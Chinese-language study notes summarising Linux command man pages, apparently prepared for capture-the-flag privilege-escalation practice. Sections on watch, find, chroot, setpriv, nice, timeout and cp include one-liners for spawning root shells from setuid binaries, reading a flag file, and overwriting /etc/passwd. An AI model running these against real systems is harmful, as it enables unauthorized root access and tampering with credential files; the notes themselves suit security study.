##### 篡改

- `--inject=syscall_set[:error=errno|:retval=value][:signal=sig][:syscall=syscall][:delay_enter=delay][:delay_exit=delay][:poke_enter=@argN=DATAN,@argM=DATAM...][:poke_exit=@argN=DATAN,@argM=DATAM...][:when=expr]`  
    对指定的系统调用集合执行系统调用篡改。

    如果指定 `delay_enter=delay` 或 `delay_exit=delay` 选项，则执行延迟注入：被跟踪进程分别在进入或退出系统调用时被延迟 `delay` 指定的时间段。`delay` 规格的格式在“时间规格格式说明”一节中描述。

    > 挑战程序 `inject=brk:signal=SIGKILL` 导致共享库加载时被终止

### watch - 定期执行程序，全屏显示输出

https://man7.org/linux/man-pages/man1/watch.1.html

```sh
watch [option ...] command
```

`watch` 重复运行 `command`，显示其输出和错误（第一屏内容）。这允许你观察程序输出随时间的变化。默认情况下，`command` 每 2 秒运行一次，`watch` 将一直运行直到被中断。标题栏会显示 `command` 的启动时间、运行时间以及退出码。

```sh
# 特权 shell 1：exec 外侧 sh -p 传递特权，内侧 sh -p 继承特权 shell
watch -x /bin/sh -p -c 'reset; /bin/sh -p 1>&0 2>&0'

# 特权 shell 2：设置当前 id 为 root，并启动特权 shell
watch -x /bin/sh -p -c 'reset; setpriv --clear-groups --regid 0 --reuid 0 /bin/sh 1>&0 2>&0'
watch -x setpriv --clear-groups --regid 0 --reuid 0 /bin/sh -c 'reset; /bin/sh 1>&0 2>&0'
watch -x chroot --userspec=root:root / /bin/sh -c 'reset; /bin/sh 1>&0 2>&0'

# 特权 shell 3：使用不降权的 shell
watch -x zsh -c 'reset; zsh 1>&0 2>&0'

# 无特权 shell：外侧 sh -c 丢失特权
watch 'reset; /bin/sh 1>&0 2>&0'
```

- `-c`, `--color`  
    解释 ANSI 颜色和样式序列。

- `-C`, `--no-color`  
    不解释 ANSI 颜色和样式序列。

- `-x`, `--exec`  
    将 `command` 传递给 `exec(3)` 调用而不是 `sh -c`。程序将启动得更快。Shell 功能（环境设置、变量和路径名展开等）将不可用。

### stdbuf - 运行 `COMMAND`，并修改其标准流的缓冲操作。

```sh
stdbuf OPTION... COMMAND
```
运行 `COMMAND`，并修改其标准流的缓冲操作。

```sh
stdbuf -i0 -o0 -e0 /bin/sh -p
```

- `-i, --input=MODE`  
    调整标准输入流缓冲

- `-o, --output=MODE`  
    调整标准输出流缓冲

- `-e, --error=MODE`  
    调整标准错误流缓冲

如果 `MODE` 为 `L`，则相应流将采用行缓冲。此选项对标准输入无效。

如果 `MODE` 为 `0`，则相应流将不缓冲。

### timeout - 运行带时间限制的命令

https://man7.org/linux/man-pages/man1/timeout.1.html

```sh
timeout [OPTION]... DURATION COMMAND [ARG]...
```

启动 `COMMAND`，如果它在 `DURATION` 之后仍在运行，则将其杀死。

```sh
# 交互 shell
timeout 0 /bin/sh -p
```

### nice - 以修改后的调度优先级运行程序

```sh
nice [OPTION] [COMMAND [ARG]...]
```

以调整后的 niceness 运行 `COMMAND`，这会影响进程调度。没有 `COMMAND` 时，打印当前 niceness。niceness 值范围为 `-20`（对进程最有利）到 `19`（对进程最不利）。

```sh
# 交互 shell
nice /bin/sh -p
```

- `-n, --adjustment=N`  
    将整数 `N` 加到 niceness 上（默认 `10`）

### ps - 报告当前进程的快照

https://www.man7.org/linux/man-pages/man1/ps.1.html

```sh
ps [选项]
```

`ps` 显示关于部分活动进程的信息

- `-o` 选项启用自定义 `stat` 列
	- `T`  表示进程因 `Ctrl-Z` 操作而被挂起
	- `S` 表示其正在等待输入时处于睡眠状态
	- `R` 表示该进程正在活跃运行
	- `+` 号代表其处于前台

**“标准”语法：** 在这种语法中，你可以使用 `-e` 列出“每个”进程，使用 `-f` 获得“完整格式”输出，包括参数。这些可以合并为单个参数 `-ef`。

**“BSD”语法：** 在这种语法中，你可以使用 `a` 列出所有用户的进程，使用 `x` 列出不在终端中运行的进程，使用 `u` 获得“用户可读”的输出。这些可以合并为单个参数 `aux`。

`ps -ef` 和 `ps aux` 都会将命令列表截断到终端的宽度。如果你无法读取进程的完整路径，可能需要放大终端（或将输出重定向到某处以避免这种截断行为）。或者，你可以传入 `w` 选项*两次*（例如 `ps -efww` 或 `ps auxww`）来禁用截断。

示例
```sh
# 读取进程信息并禁用截断
ps auxww
```

### kill —— 向指定的进程或进程组发送指定的信号

https://www.man7.org/linux/man-pages/man1/kill.1.html

```sh
kill  [-signal|-s signal|-p]  [-q value] [-a] [--timeout
milliseconds signal] [--] PID[:_inode_]...

kill  [-signal|-s signal] PID[:_inode_]...

kill -l [number|0xsigmask] | -L

kill -d PID[:_inode_]
```

如果未指定信号，则发送 `TERM` 信号。该信号的默认动作是终止进程。进程可为 `TERM` 信号安装处理程序，以便在有序终止之前执行清理步骤。

`KILL` 信号（编号 9），无法被捕获，因此不会给目标进程在终止前执行任何清理的机会。

- `-s, --signal signal`  
    要发送的信号。参数值为名称或编号。

- `-l, --list [number|0xsigmask]`  
    打印信号名称列表，将给定的信号编号转换为名称，或将给定的信号掩码转换为名称。信号信息在 `/usr/include/linux/signal.h`

```sh
# 发送强制终止信号
kill -s 9 目标进程
```

## 用户

https://man7.org/linux/man-pages/man1/id.1.html

### id — 打印真实和有效用户 ID 及组 ID

```sh
id [OPTION]... [USER]...
```

为每个指定的 `USER` 打印用户和组信息，或（省略 `USER` 时）为当前进程打印。

- `-g, --group`  
    仅打印有效组 ID

- `-G, --groups`  
    打印所有组 ID

- `-n, --name`  
    为 `-u`、`-g`、`-G` 打印名称而不是数字

- `-r, --real`  
    与 `-u`、`-g`、`-G` 一起使用时，打印真实 ID 而不是有效 ID

- `-u, --user`  
    仅打印有效用户 ID

### unshare - 在新命名空间中运行程序

https://www.man7.org/linux/man-pages/man1/unshare.1.html

```sh
unshare [options] [program [arguments]]
```

`unshare` 命令创建新的命名空间（如下文所述命令行选项所指定），然后执行指定的 `program`。如果未给出 `program`，则运行 `${SHELL}`。如果未设置 `SHELL`，则使用用户 `passwd(5)` 条目中的 shell。如果那里也未定义 shell，则使用 `/bin/sh` 作为后备。

```sh
# 待测试，在命名空间内设置 id 为 root 的 交互式 shell
unshare -Urm /bin/sh
```

- `-m`, `--mount[=file]`  
    创建新的 mount 命名空间。如果指定了 `file`，则通过在 `file` 处创建 bind mount 使命名空间持久化。注意 `file` 必须位于传播类型不是 `shared` 的挂载上（否则会产生错误）。当不确定当前设置时，使用命令 `findmnt -o+PROPAGATION`。另请参见下面的示例。

- `-U`, `--user[=file]`  
    创建新的 user 命名空间。如果指定了 `file`，则通过在 `file` 处创建 bind mount 使命名空间持久化。

- `-r`, `--map-root-user`  
    仅在当前有效用户和组 ID 已映射到新创建的 user 命名空间中的超级用户 UID 和 GID 之后运行程序。这使得即使以非特权方式运行，也可以方便地获得管理新创建命名空间各个方面所需的能力（例如在网络命名空间中配置接口或在 mount 命名空间中挂载文件系统）。作为便利功能，它不支持更复杂的用例，例如映射多个 UID 和 GID 范围。此选项隐含 `--setgroups=deny` 和 `--user`。此选项等效于 `--map-user=0 --map-group=0`。


### chroot - 以特殊的根目录运行命令或交互式 shell ⚔️

```sh
chroot [OPTION]... NEWROOT [COMMAND [ARG]...]
```

以根目录设置为 `NEWROOT` 运行 `COMMAND`。
> 判断 euid，可设置 ruid

```sh
# 修改真实用户与组 id 到 root，启动特权 shell
chroot --userspec=root:root / /bin/sh
```

- `--groups=G_LIST`  
    以 `g1,g2,..,gN` 指定补充组

- `--userspec=USER:GROUP`  
    指定要使用的用户和组（ID 或名称）

- `--skip-chdir`  
    不将工作目录更改为 `/`

### runuser - 以替代用户和组 ID 运行命令

```sh
runuser [options] -u user [[--] command [argument...]]

runuser [options] [-] [user [argument...]]
```

`runuser` 可用于以替代用户和组 ID 运行命令。如果未给出 `-u` 选项，`runuser` 回退到与 `su` 兼容的语义并执行 shell。`runuser` 与 `su` 命令的区别在于 `runuser` 不询问密码（因为它只能由 root 用户执行），并且使用不同的 PAM 配置。`runuser` 命令不必以 set-user-ID 权限安装。

不带参数调用时，`runuser` 默认以 `root` 身份运行交互式 shell。

> 判断 ruid

### sudo —— 以其他用户的身份执行命令

[官网文档](https://www.sudo.ws/)
[linux 手册](https://man7.org/linux/man-pages/man8/sudo.8.html)

```sh
sudo -h | -K | -k | -V
sudo -v [-ABkNnS] [-g group] [-h host] [-p prompt] [-u user]
sudo -l [-ABkNnS] [-g group] [-h host] [-p prompt] [-U user] [-u user]
    [command [arg ...]]
sudo [-ABbEHnPS] [-C num] [-D directory] [-g group] [-h host] [-p prompt]
    [-R directory] [-T timeout] [-u user] [VAR=value] [-i | -s]
    [command [arg ...]]
sudoedit [-ABkNnS] [-C num] [-D directory] [-g group] [-h host] [-p prompt]
    [-R directory] [-T timeout] [-u user] file ...
```

`sudo` 允许被许可的用户以超级用户或安全策略指定的其他用户身份执行 `command`。调用用户的实际（*而非*有效）用户 ID 用于确定查询安全策略时使用的用户名。
> 判断 ruid

`sudo` 默认以 `root` 身份运行命令.  
`sudo` 通过检查策略来确定用户是否被授权以 `root` 身份运行命令。这些策略在 `/etc/sudoers` 文件中定义（似乎此文件本身即需要 root 权限读取）

示例
```sh
sudo bash -c "多条命令"
```
- sudo 后执行一条命令，若尝试执行复杂操作，最简单的是开启子进程 shell

参数
- `-u 用户名` 切换到用户后运行
- `-l, --list`

	- 如果未指定命令，则列出调用用户（或由 `-U` 选项指定的用户）在当前主机上的权限。若指定 `-ll`，且安全策略支持详细输出格式，则会采用更长的列表格式。

	- 如果指定了命令，且安全策略允许调用用户（或由 `-U` 选项指定的用户）在当前主机上执行该命令，则会显示该命令的完全限定路径及其所有参数。若指定 `-ll`（且安全策略支持），则会以详细格式显示匹配规则以及该命令。如果指定了命令但策略不允许，`sudo` 将以状态值 1 退出。

- `-s`, `--shell`  
    如果设置了 `SHELL` 环境变量，则运行它指定的 shell；否则运行调用用户密码数据库条目指定的 shell。如果指定了 `command`，则使用 `-c` 选项将其作为简单命令传递给 shell。`command` 和任何 `arg` 在将每个字符（包括空白）用反斜杠（`\`）转义后（字母数字、下划线、连字符和美元符号除外）用空格连接。如果未指定 `command`，则执行交互式 shell。大多数 shell 在指定 `command` 时与交互式会话相比行为不同；详情请查阅 shell 手册。

### setpriv - 以不同的 Linux 权限设置运行程序 ⚔️

```sh
setpriv [options] program [arguments]
```

设置或查询各种跨 `execve(2)` 继承的 Linux 权限设置。
> 判断 euid，可设置 ruid

```sh
# 修改真实用户与组 id 到 root，启动特权 shell
setpriv --clear-groups --regid 0 --reuid 0 /bin/sh
```

- `--rgid gid`, `--egid gid`, `--regid gid`  
    设置实际、有效或两者的 GID。`gid` 参数可以作为文本组名给出。

    为安全起见，如果设置任何主 `gid`，你必须指定 `--clear-groups`、`--groups`、`--keep-groups` 或 `--init-groups` 之一。

- `--ruid uid`, `--euid uid`, `--reuid uid`  
    设置实际、有效或两者的 UID。`uid` 参数可以作为文本登录名给出。

    设置 `uid` 或 `gid` 不会更改能力，尽管最后的 exec 调用可能会更改能力。这意味着，如果你是 root，你可能想执行类似以下操作：

    ```sh
    setpriv --reuid=1000 --regid=1000 --inh-caps=-all
    ```

### su - 以替代的用户和组 ID 执行命令

https://www.man7.org/linux/man-pages/man1/su.1.html

```sh
su [options] [-] [user|UID [argument...]]
```

切换至目标 USER  
单独使用 `-` 表示 `-l`。
如果未给出 USER，则假设为 root。

`su` 是一个 `root` 身份的 setuid 二进制文件。在允许用户提权到 `root` 之前，它会检查用户是否知道 `root` 密码

#### 选项

- `-c`, `--command` `command`  
  通过 `-c` 选项将 `command` 传递给 shell。通过 [setsid(2)] 创建新会话。若要保持同一会话，请参考 `--session-command`。

- `-`, `-l`, `--login`  
  以登录 shell 启动 shell，环境类似于真实登录。  
    
  注意，在基于 [systemd(1)] 的系统上，新会话可能被定义为系统的真实入口点。然而，从这一角度看，`su` 不会（通过 PAM）创建真实会话。你需要使用 [systemd-run(1)] 或 [machinectl(1)] 等工具来启动完整、真实的会话。  
    
  `su` 会执行以下操作：  
    
    - 清除所有环境变量，但 `TERM`、`COLORTERM`、`NO_COLOR` 以及由 `--whitelist-environment` 指定的变量除外  
    - 初始化环境变量 `HOME`、`SHELL`、`USER`、`LOGNAME` 和 `PATH`  
    - 切换到目标用户的主目录  
    - 将 shell 的 `argv[0]` 设置为 `-`，以使 shell 成为登录 shell

  > `su` 与 `su -l` 分别使用 `/etc/pam.d/su` `/etc/pam.d/su-l` 这两个不同的 PEM 文件

## 文件与目录操作

> 文件覆盖/移除时，检查目录权限，而非文件


https://www.man7.org/linux/man-pages/man1/mktemp.1.html

### `mktemp` - 创建临时文件或目录

```sh
mktemp [OPTION]... [TEMPLATE]
```

安全地创建临时文件或目录，并打印其名称。`TEMPLATE` 必须在其最后一个组成部分中至少包含 3 个连续 `X`。如果未指定 `TEMPLATE`，则使用 `tmp.XXXXXXXXXX`，并隐含 `--tmpdir`。创建的文件权限为 `u+rw`，目录权限为 `u+rwx`，再减去 `umask` 限制。

- `-d, --directory`  
    创建目录，而不是文件

- `--suffix=SUFF`  
    将 `SUFF` 追加到 `TEMPLATE`；`SUFF` 不得包含斜杠。如果 `TEMPLATE` 不以 `X` 结尾，则隐含此选项

### basename - 从文件名中去除目录和后缀

https://www.man7.org/linux/man-pages/man1/basename.1.html

```sh
basename NAME [SUFFIX]
basename OPTION... NAME...
```

打印 `NAME`，并移除任何前导目录组件。如果指定，还会移除末尾的 `SUFFIX`。

- `-a, --multiple`  
    支持多个参数，并将每个参数视为一个 `NAME`

- `-s, --suffix=SUFFIX`  
    移除末尾的 `SUFFIX`；隐含 `-a`

- `-z, --zero`  
    以 `NUL` 而不是换行结束每个输出行

```console
$ basename /usr/bin/sort
sort

$ basename include/stdio.h .h
stdio

$ basename -s .h include/stdio.h
stdio

$ basename -a any/str1 any/str2
str1
str2
```

### dirname - 从文件名中去除最后一个组件

https://www.man7.org/linux/man-pages/man1/dirname.1.html

```sh
dirname [OPTION] NAME...
```

输出每个 `NAME`，移除其最后一个非斜杠组件及末尾斜杠；如果 `NAME` 不含 `/`，则输出 `'.'`（表示当前目录）。

- `-z, --zero`  
    以 `NUL` 而不是换行结束每个输出行

```console
$ dirname /usr/bin/
/usr

$ dirname dir1/str dir2/str
dir1
dir2

$ dirname stdio.h
.
```

### file - 确定文件类型

https://www.man7.org/linux/man-pages/man1/file.1.html

```sh
file [-bcdEhiklLNnprsSvzZ0] [--apple] [--exclude-quiet]
[--extension] [--mime-encoding] [--mime-type] [-e testname]
[-F separator] [-f namefile] [-m magicfiles] [-P name=value]
file ... file -C [-m magicfiles] file [--help]
```

`file` 会尝试对每个参数进行分类。测试分为三组，按以下顺序执行：文件系统测试、魔数测试和语言测试。第一个成功的测试会导致文件类型被打印出来。

### find - 在目录层次结构中搜索文件

https://www.man7.org/linux/man-pages/man1/find.1.html

https://www.gnu.org/software/findutils/manual/html_node/index.html

```sh
find   [-H] [-L] [-P] [-D debugopts] [-Olevel] [starting-point...]
       [expression]
```

如果未指定搜索条件，`find` 将匹配所有文件。  
如果未指定搜索位置，`find` 将使用当前工作目录（`.`）。  

示例

```sh
# 分区恢复时查找 home 目录

# 查找特异文件
sudo find /mnt/lost+found/ -name 特异文件名 -type f

# 查找用户名
sudo find /mnt/lost+found/ -name 用户名 -type d
```

```sh
# 在根目录下查找，忽略竞争条件文件
# 若不可读，则跳过文件与目录
# 否则对于文件名为 flag 且类型不为目录的文件：输出文件名，并调用 grep 打印目标字符串。若 grep 成功则退出（ grep 成功时返回0，对应 -exec 返回 true，于是继续 -quit）
find / -ignore_readdir_race \
  '!' -readable -prune \
  -o \
  -name flag '!' -type d -print -exec grep 'pwn' {} ';' -quit

# 交互 shell
find . -exec /bin/sh -p \;
```

参数：
- `-P`  
	永不跟随符号链接。这是默认行为。
- `-L`  
	跟随符号链接。
- `-H`  
	不要跟随符号链接，除非在处理命令行参数时。

表达式：
- `!` 
  非（注意转义）
- `-name pattern`   
	基础文件名匹配 pattern
- `-quit`  
	立即退出。
- `-readable`  
  匹配当前用户可读的文件。
- `-prune True`  
  如果文件是目录，则不要进入其中。

- `-print True`
  在标准输出上打印完整的文件名，后跟换行符。

GLOBAL OPTIONS
- `-ignore_readdir_race`
  通常情况下，`find` 在无法统计文件时会发出错误消息。如果你指定了此选项，并且在 `find` 从目录中读取文件名与尝试统计该文件之间的时间内，文件被删除，则不会显示任何错误消息。
- `-maxdepth levels`  
	最多向下遍历命令行参数指定的目录层数（一个非负整数）。-maxdepth 0 表示仅对命令行参数应用测试和操作。

运算符
- `expr1 expr2`
  and; 若表达式1为假，则不计算表达式2
- `expr1 -o expr2`   
  or; 如果 expr1 为真，则不计算 expr2。

操作：
- `-exec command`
	执行 command；如果返回 0 状态则返回 true。
	find 的所有后续参数被视为 command 的参数，直到遇到一个由 `;` 或 `+` 组成的参数为止。（在shell中需对分号进行转义或引号包裹为字面量）
	在 command 的参数中，字符串 `{}` 将被当前正在处理的文件名替换，而不仅仅是在单独的参数中

#### 表达式

##### 测试

- `-type c`  
    文件类型为 `c`：

    - `d`  
        目录
    - `p`  
        命名管道（FIFO）
    - `f`  
        常规文件
    - `l`  
        符号链接；如果 `-L` 选项或 `-follow` 选项生效，则此值永远不为真，除非符号链接已损坏。如果你想在 `-L` 生效时搜索符号链接，请使用 `-xtype`。
    - `s`  
        套接字

    要一次搜索多个类型，可以提供以逗号 `,` 分隔的类型字母组合列表（GNU 扩展）。

- `-perm -mode`  
    文件设置了所有权限位 `mode`。此形式接受符号模式，这通常是你要使用它们的方式。如果使用符号模式，必须指定 `u`、`g` 或 `o`。请参见 **示例** 一节了解一些说明性示例。
    > 至少为设置的权限，即 >=

- `-path pattern`  
    文件名匹配 shell 模式 `pattern`
    
### mkfifo - 创建先进先出的命名管道

https://www.man7.org/linux/man-pages/man1/mkfifo.1.html

```bash
mkfifo [选项]... 名称...
```

使用指定的名称创建持久化命名管道（FIFO）。  
阻塞，读取前需写入，并且写入后阻塞到被读取为止。  
想象容量为1的栈，入栈后需出栈。

### ln （硬链接/软链接）

https://www.man7.org/linux/man-pages/man1/ln.1.html

```sh
ln [选项]... [-T] 目标 链接名
ln [选项]... 目标
ln [选项]... 目标... 目录
ln [选项]... -t 目录 目标...
```

在第一种格式中，创建具有指定链接名且指向指定目标的链接。在第二种格式中，在当前目录创建指向目标位置的链接。在第三、四种格式中，在指定目录中创建指向指定目标的链接。默认创建硬链接，当使用 --symbolic 时创建符号链接。

参数：
- `-s, --symbolic`  
	创建符号链接而非硬链接

- `-f, --force`  
    删除已存在的目标文件

- `-n, --no-dereference`  
    如果 `LINK_NAME` 是指向目录的符号链接，则将其视为普通文件
例：
```sh
# 创建目标文件的符号链接
ln -s /target_file symbol_link

# 创建目录的符号链接，若已存在则作为文件覆盖，而不是解析符号链接
ln -sfn /target_dir symbol_link
```

### mv - 移动/重命名文件

https://www.gnu.org/savannah-checkouts/gnu/coreutils/manual/html_node/mv-invocation.html

https://www.man7.org/linux/man-pages/man1/mv.1.html

```sh
mv [option]... [-T] source dest
mv [option]... source... directory
mv [option]... -t directory source...
```

- 如果给出两个文件名，`mv` 将第一个文件移动到第二个。

- 如果给出 `--target-directory`（`-t`）选项，或者未给出该选项时，如果最后一个文件是目录且未给出 `--no-target-directory`（`-T`）选项，则 `mv` 将每个 `source` 文件移动到指定目录，并使用各 `source` 的名称。

要移动文件，`mv` 通常只是重命名它。然而，如果由于目标文件系统不同而无法重命名，`mv` 会回退到像 `cp -a` 那样复制，然后（假设复制成功）删除原始文件。如果复制失败，`mv` 会删除目标中任何部分创建的副本。

```sh
mv /my_passwd /etc/passwd
```

### rm - 删除文件或目录

https://www.man7.org/linux/man-pages/man1/rm.1.html

```sh
rm [OPTION]... FILE...
```

`rm` 会删除每个指定的文件。默认情况下，它不会删除目录。

选项：
- `-f, --force`
	忽略遇到的任何错误（不存在的文件和参数），永不提示
- `-r, -R, --recursive`  
	递归删除目录及其包含的所有文件
- `--no-preserve-root`
	无 `/` 根目录保护

```sh
# 删除目录及其中所有内容
rm -rf 示例目录
```

### mkdir —— 创建目录

https://www.man7.org/linux/man-pages/man1/mkdir.1.html

```sh
mkdir [OPTION]... DIRECTORY...
```

如果目录不存在，则创建该目录（或多个目录）。

参数：
- `-p, --parents`  
    如果存在错误，则不报错，按需创建父目录（创建重复父目录不报错），其文件权限不受任何 -m 选项影响

### touch - 创建文件，或修改文件时间戳

https://www.man7.org/linux/man-pages/man1/touch.1.html

```sh
touch [OPTION]... FILE...
```

将每个文件的访问时间和修改时间更新为当前时间。 

如果未指定 `-c` 或 `-h` 参数，不存在的 `FILE` 参数将被创建为空文件。 

当 `FILE` 参数字符串为 `-` 时，将被特殊处理，导致 `touch` 命令更改与标准输出关联的文件的时间戳。

### cp —— 复制文件、创建软硬链接、覆盖删除、选择保留属性

https://www.man7.org/linux/man-pages/man1/cp.1.html

```sh
cp [OPTION]... [-T] SOURCE DEST
cp [OPTION]... SOURCE... DIRECTORY
cp [OPTION]... -t DIRECTORY SOURCE...
```

将 SOURCE 复制到 DEST，或将 SOURCE(s) 复制到 DIRECTORY。

```sh
# 丢弃属性，复制到当前目录。任意读取
cp --no-preserve=all /flag . 

# 仅复制属性，保留全部属性（root 与 s 位）到自定义二进制文件（脚本的 s 位被忽略）
cp --attributes-only --archive /usr/bin/cp ./myprogram
```

参数：
- `-R, -r, --recursive`     
	递归复制目录内容

- `--remove-destination`  
	强制替换，先删除已存在的目标文件，然后创建一个全新的文件。

- ` -f 或 --force`  
	强制覆盖，如果目标文件存在且无法被打开（例如权限不足），尝试删除它后再复制。
	如果目标文件可以被打开，尝试直接覆盖其内容。

- `--preserve[=ATTR_LIST]`  
    保留指定属性

- `--no-preserve=ATTR`  
	丢弃属性，在复制时不保留指定的源文件属性。
	常用的属性包括 mode（权限）、ownership（所有者）、timestamps（时间戳）和 all（所有）。

- `--attributes-only`  
    不复制文件数据，仅复制属性

- `-a, --archive`  
	完全保留，保留源文件的所有属性，包括所有者、组、权限、时间戳和链接。


### mkdir - 创建目录

```bash
mkdir [OPTION]... DIRECTORY...
```

如果目录尚不存在，则创建这些 `DIRECTORY`。

- `-m, --mode=MODE`
  设置文件模式（如同 `chmod`），而不是 `a=rwx - umask`
- `-p, --parents`
  如果已存在则不报错，按需创建父目录，其文件模式不受任何 `-m` 选项影响
- `-v, --verbose`
  为每个创建的目录打印一条消息
- `-Z`
  将每个创建的目录的 SELinux 安全上下文设置为默认类型
- `--context[=CTX]`
  类似 `-Z`，或者如果指定了 `CTX`，则将 SELinux 或 SMACK 安全上下文设置为 `CTX`

### ls - 列出目录内容

https://www.man7.org/linux/man-pages/man1/ls.1.html

```bash
ls [OPTION]... [FILE]...
```

列出关于 `FILE` 的信息（默认当前目录）。如果未指定 `-cftuvSUX` 或 `--sort`，则按字母顺序排序条目。

- `-a, --all` 🛠️
  不忽略以 `.` 开头的条目。

- `-A, --almost-all`
  不列出隐含的 `.` 和 `..`。

- `--author`
  与 `-l` 一起使用时，打印每个文件的作者。

- `-b, --escape`
  对非图形字符打印 C 风格转义。

- `--block-size=SIZE`
  与 `-l` 一起使用时，打印大小时按 `SIZE` 缩放；例如 `--block-size=M`；参见下面的 `SIZE` 格式。

- `-c`
  与 `-lt` 一起使用时：按 `ctime`（文件状态信息最后更改时间）排序并显示 `ctime`；与 `-l` 一起使用时：显示 `ctime` 并按名称排序；否则：按 `ctime` 排序，最新在前。

- `-C`
  按列列出条目。

- `--color[=WHEN]` 🛠️
  按 `WHEN` 为输出着色；更多信息见下文。
    > 有时终端 ls 无色彩，添加 `--color=auto`

- `-d, --directory`
  列出目录本身，而不是其内容。

- `-D, --dired`
  生成为 Emacs 的 `dired` 模式设计的输出。

- `-f`
  等同于 `-a -U`。

- `-F, --classify[=WHEN]`
  按 `WHEN` 向条目追加指示符（`*/=>@|` 之一）。

- `--file-type`
  类似 `-F`，但不追加 `*`。

- `--format=WORD`
  使用 `WORD` 格式：`across`、`horizontal`（`-x`）、`commas`（`-m`）、`long`（`-l`）、`single-column`（`-1`）、`verbose`（`-l`）、`vertical`（`-C`）。

- `--full-time`
  类似 `-l --time-style=full-iso`。

- `-g`
  类似 `-l`，但不列出所有者。

- `--group-directories-first`
  将目录分组排在文件之前。

- `-G, --no-group`
  在长列表中，不打印组名。

- `-h, --human-readable`
  与 `-l` 和 `-s` 一起使用时，以类似 `1K`、`234M`、`2G` 等格式打印大小。

- `--si`
  同样如此，但使用 1000 的幂而不是 1024。

- `-H, --dereference-command-line`
  跟随命令行中列出的符号链接。

- `--dereference-command-line-symlink-to-dir`
  跟随命令行中每个指向目录的符号链接。

- `--hide=PATTERN`
  不列出匹配 shell `PATTERN` 的隐含条目（会被 `-a` 或 `-A` 覆盖）。

- `--hyperlink[=WHEN]`
  按 `WHEN` 为文件名添加超链接。

- `--indicator-style=WORD`
  向条目名称追加样式为 `WORD` 的指示符：`none`（默认）、`slash`（`-p`）、`file-type`（`--file-type`）、`classify`（`-F`）。

- `-i, --inode`
  打印每个文件的索引号。

- `-I, --ignore=PATTERN`
  不列出匹配 shell `PATTERN` 的隐含条目。

- `-k, --kibibytes`
  文件系统使用量默认使用 1024 字节块；仅与 `-s` 和每个目录总计一起使用。

- `-l` 🛠️
  使用长列表格式。

- `-L, --dereference`
  当显示符号链接的文件信息时，显示该链接所引用文件的信息，而不是链接本身的信息。

- `-m`
  用逗号分隔的条目列表填满宽度。

- `-n, --numeric-uid-gid`
  类似 `-l`，但列出数字用户 ID 和组 ID。

- `-N, --literal`
  打印条目名称时不加引号。

- `-o`
  类似 `-l`，但不列出组信息。

- `-p, --indicator-style=slash`
  向目录追加 `/` 指示符。

- `-q, --hide-control-chars`
  用 `?` 代替非图形字符打印。

- `--show-control-chars`
  原样显示非图形字符；这是默认行为，除非程序是 `ls` 且输出是终端。

- `-Q, --quote-name`
  将条目名称括在双引号中。

- `--quoting-style=WORD`
  对条目名称使用引号样式 `WORD`：`literal`、`locale`、`shell`、`shell-always`、`shell-escape`、`shell-escape-always`、`c`、`escape`（覆盖 `QUOTING_STYLE` 环境变量）。

- `-r, --reverse`
  排序时反转顺序。

- `-R, --recursive` 🛠️
  递归列出子目录。
  > 但通常使用命令 `tree` 格式化递归显示

- `-s, --size`
  以块为单位打印每个文件的分配大小。

- `-S`
  按文件大小排序，最大在前。

- `--sort=WORD`
  将默认的 `name` 排序改为 `WORD`：`none`（`-U`）、`size`（`-S`）、`time`（`-t`）、`version`（`-v`）、`extension`（`-X`）、`name`、`width`。

- `--time=WORD`
  选择用于显示或排序的时间戳；访问时间（`-u`）：`atime`、`access`、`use`；元数据更改时间（`-c`）：`ctime`、`status`；修改时间（默认）：`mtime`、`modification`；创建时间：`birth`、`creation`；与 `-l` 一起使用时，`WORD` 决定显示哪个时间；与 `--sort=time` 一起使用时，按 `WORD` 排序（最新在前）。

- `--time-style=TIME_STYLE`
  与 `-l` 一起使用的时间/日期格式；参见下面的 `TIME_STYLE`。

- `-t`
  按时间排序，最新在前；参见 `--time`。

- `-T, --tabsize=COLS`
  假定制表符停靠点为每 `COLS` 列，而不是 8。

- `-u`
  与 `-lt` 一起使用时：按访问时间排序并显示访问时间；与 `-l` 一起使用时：显示访问时间并按名称排序；否则：按访问时间排序，最新在前。

- `-U`
  不排序目录条目。

- `-v`
  对文本中的（版本）数字进行自然排序。

- `-w, --width=COLS`
  将输出宽度设置为 `COLS`。`0` 表示不限制。

- `-x`
  按行列出条目，而不是按列。

- `-X`
  按条目扩展名字母顺序排序。

- `-Z, --context`
  打印每个文件的任何安全上下文。

- `--zero`
  以 `NUL` 而不是换行结束每个输出行。

- `-1`
  每行列出一个文件。

`SIZE` 参数是一个整数和可选单位（例如：`10K` 表示 `10*1024`）。单位有 `K,M,G,T,P,E,Z,Y,R,Q`（1024 的幂）或 `KB,MB,...`（1000 的幂）。也可以使用二进制前缀：`KiB=K`、`MiB=M`，等等。

`TIME_STYLE` 参数可以是 `full-iso`、`long-iso`、`iso`、`locale` 或 `+FORMAT`。`FORMAT` 的解释方式与 `[date(1)]` 中相同。如果 `FORMAT` 为 `FORMAT1<newline>FORMAT2`，则 `FORMAT1` 适用于非近期文件，`FORMAT2` 适用于近期文件。以 `posix-` 为前缀的 `TIME_STYLE` 仅在 POSIX locale 外生效。此外，`TIME_STYLE` 环境变量设置要使用的默认样式。

`WHEN` 参数默认为 `always`，也可以是 `auto` 或 `never`。

使用颜色区分文件类型在默认情况下以及使用 `--color=never` 时均被禁用。使用 `--color=auto` 时，仅当标准输出连接到终端时，`ls` 才发出颜色代码。`LS_COLORS` 环境变量可以更改设置。使用 `[dircolors(1)]` 命令进行设置。

**退出状态：**

- `0`
  如果正常。

- `1`
  如果存在轻微问题（例如无法访问子目录）。

- `2`
  如果存在严重问题（例如无法访问命令行参数）。

### du - 估算文件空间使用量

https://www.man7.org/linux/man-pages/man1/du.1.html

https://www.gnu.org/software/coreutils/manual/html_node/du-invocation.html

```sh
du [OPTION]... [FILE]...
du [OPTION]... --files0-from=F
```

不带参数时，`du` 报告表示当前目录处或当前目录下的文件所需的空间。通常以 1024 字节为单位打印空间，但可以覆盖（参见“块大小”）。

- `-c`, `--total`  
    整合为总大小
	
- `-h, --human-readable`  
	为每个大小附加大小单位字母（例如，1K 234M 2G）

- `-s`, `--summarize`  
    仅显示每个参数的总计。

- `-k`  
    以 1024 字节块打印大小，覆盖默认块大小（参见“块大小”）。此选项等价于 `--block-size=1K`。
    
## 系统控制与信息

### `lsblk` - 列出块设备

https://www.man7.org/linux/man-pages/man8/lsblk.8.html

```sh
lsblk [options] [device...]
```

